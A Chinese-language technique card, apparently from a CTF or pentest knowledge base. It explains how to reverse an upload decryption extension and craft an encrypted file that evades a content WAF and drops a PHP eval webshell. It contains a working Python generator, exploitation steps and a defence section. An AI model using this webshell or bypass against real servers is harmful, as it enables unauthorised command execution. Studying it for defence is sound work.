---
id: web-generic-file-upload-encrypted-upload-so-zlib-xor0c-format-reverse-webshell
title: 上传加密扩展（.so）逆向后构造密文文件上传：zlib 压缩 + 逐字节 XOR 0xC，文件头 32 字节 hex(MD5) + 8 字节小端明文长度 + 8 字节小端密文长度 + 密文，扩展解密还原 .php webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: encrypted-upload-extension-so-format-reverse-webshell
tags:
- php
- file-upload
- waf-bypass
- so-extension
- zlib
- xor
- webshell
- reverse
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:35:43+08:00'
  notes: 已对照原文与截图核对：cc.py 的 zlib.compress + 逐字节 XOR 0xc + md5、WinHex 中 32 字节 hex(MD5)+8 字节小端明文长度(0x1A)+8 字节小端密文长度(0x22)+密文、上传成功路径回显均与截图一致；扩展与格式细节为据截图推断已在卡内注明；未实际复现
url: /docs/web/generic/file-upload/web-generic-file-upload-encrypted-upload-so-zlib-xor0c-format-reverse-webshell/
draft: false
kb_aliases:
- 上传加密扩展逆向
- .so 加密上传格式
- zlib xor 0xc 密文上传
- 构造已加密文件绕 WAF
- md5+长度头密文文件
- 解密型上传扩展
---

## 一句话结论

目标上传点装了服务端加密扩展（备份包 `www.zip` 中可见 `.so` 与 php 文件）：上传内容由扩展按自研格式解密后落盘。逆向 `.so` 得算法——明文 `zlib.compress` 后逐字节 `^ 0xC`，文件格式为 `32 字节 hex(MD5(密文)) + 8 字节小端明文长度 + 8 字节小端密文长度 + 密文`。攻击者用 Python 生成密文并按格式拼出文件直接上传（上传的是密文，WAF 看不到 `<?php` 明文），扩展解密后把明文 webshell 写到 Web 目录（响应返回落盘路径 `.../ac.php`），菜刀连接即得命令执行并读 flag。

## 原理

- 上传点前置内容检测（WAF），明文 `<?php eval(...);?>` 会被拦；服务端则用加密扩展在落盘前解密，即上传内容必须是扩展能识别的密文格式。
- 逆向 `.so`（结合备份里的 php 文件与上传点行为）得到：
  - 密文 = 对 `zlib.compress(明文)` 的每个字节 `chr(ord(b) ^ 0xC)`；
  - 文件头：`MD5(密文)` 的十六进制串（32 字节 ASCII）做完整性校验；随后是明文长度与密文长度（8 字节小端整数；WinHex 截图里 0x1A=26、0x22=34），再跟密文本体。
  - 原文脚本 `cc.py` 只做 `zlib.compress + XOR 0xC + MD5`（密文写入 aa.txt），长度字段在 WinHex 中手工补齐。
- 扩展是“解密后写盘”，上传一个格式正确的密文文件等价于上传其解密后的明文——明文是 webshell，但请求体里没有任何明文特征，内容检测只看到二进制密文。
- 成功响应给出落盘目录与文件名（`successfully uploaded! dir: ./<随机目录>/<md5>/ac.php`），之后就是普通 webshell 访问。

## 触发条件

- 上传点有基于内容特征（明文 `<?php`/eval 等）的 WAF/检测，但服务端启用上传加密扩展并会解密写入。
- 能拿到扩展文件（如备份包 www.zip）或能黑盒猜出格式；具备逆向 `.so` 的能力。
- 扩展解密结果按原文件名/扩展名落盘到 Web 可访问目录。
- 服务器 PHP 允许 webshell 所需函数。

## 利用步骤

1. 扫描发现备份文件（如 `www.zip`），下载解压得到 `.so`、php 文件。
2. 上传明文 php 试探（原文上传 php 得到 phpinfo 输出），结合 `.so` 确认流程：zlib 压缩、MD5 校验、逐字节 XOR 0xC。
3. 写脚本：`zlib.compress(webshell)` → 每字节 `^ 0xC` → 求 MD5 → 输出密文与 md5。
4. 用 WinHex/脚本拼文件：`md5hex(32B) + len(明文)(8B LE) + len(密文)(8B LE) + 密文`。
5. 上传该文件；响应给出 `dir: .../ac.php` 即落盘成功。
6. 菜刀/蚁剑连接 `http://target/<dir>/ac.php`，执行命令读 flag。

## PoC

```python
import zlib, hashlib

webshell = '<?php @eval($_POST[x]);?>'
plain_len = len(webshell)
cipher = bytes(b ^ 0x0C for b in zlib.compress(webshell.encode()))
md5_hex = hashlib.md5(cipher).hexdigest().encode()      # 32 字节 ASCII
blob = md5_hex + plain_len.to_bytes(8, 'little') + len(cipher).to_bytes(8, 'little') + cipher
open('ac.php', 'wb').write(blob)                          # 实际把该文件上传到目标
```

```text
# 文件头布局（WinHex 截图对应：0x1A=26、0x22=34）
62 30 36 ... 63            32B MD5 十六进制字符串
1A 00 00 00 00 00 00 00    明文长度 26（小端）
22 00 00 00 00 00 00 00    密文长度 34（小端）
74 90 BF BD ...            密文（zlib + XOR 0xC）
```

```text
# 上传响应
successfully uploaded! dir: ./<随机目录>/<md5>/ac.php
# 之后用菜刀连接该 URL，执行 ls / id 等读 flag
```

## 变体与关联

- 变体：算法不同（AES/不同 XOR 密钥）、长度字段 4 字节、MD5 放尾部；逆向时抓“解密后写盘”的符号或对比上传前后文件。
- 关联：[[web-generic-file-upload-encrypted-webshell-av-bypass]]（传输层加密马绕内容检测，另一思路）；[[web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput]]（明文内容 WAF 绕过）。
- 边界：扩展只加密不解密上传（单向），或落盘被重命名为非可执行扩展时此路不通。

## 检测与防御

- 防御：不要把安装包、备份包（www.zip）与 `.so` 留在 Web 目录；上传内容应在解密后再按明文检测；上传目录禁止脚本执行；扩展对格式/校验失败应拒绝写盘。
- 检测：上传请求体为二进制/高熵且带 32 字节可见 hex 头；上传目录出现新 php 文件却无对应明文请求；Web 进程写入 .php；菜刀特征流量。
